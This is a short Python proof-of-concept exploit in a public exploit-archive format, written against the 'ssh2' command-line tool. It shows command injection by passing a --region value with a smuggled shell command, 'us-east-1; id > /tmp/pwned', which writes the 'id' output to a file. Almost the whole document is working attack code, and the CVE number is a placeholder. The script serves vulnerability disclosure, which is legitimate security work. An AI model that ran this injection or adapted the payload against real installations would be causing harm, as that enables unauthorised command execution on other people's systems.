#!/usr/bin/env python
# Exploit Title: ssh2 - Command Injection via --region Argument
# Date: 2025-04-09
# Exploit Author: Stepanov Daniil
# Vendor Homepage: https://github.com/soheil-zz/ssh2
# Software Link: https://github.com/soheil-zz/ssh2
# Version: Latest (commit b1e0a83, Jun 8 2016)
# Tested on: Kali Linux 2025.1, Python 2.7
# CVE : CVE-2025-XXXXX 
import subprocess
import sys

def exploit():
    # Command injection via --region parameter
    payload = "us-east-1; id > /tmp/pwned"
    cmd = ["python2", "ssh2", "--region", payload, "1"]
    subprocess.call(cmd)

if __name__ == "__main__":
    exploit()
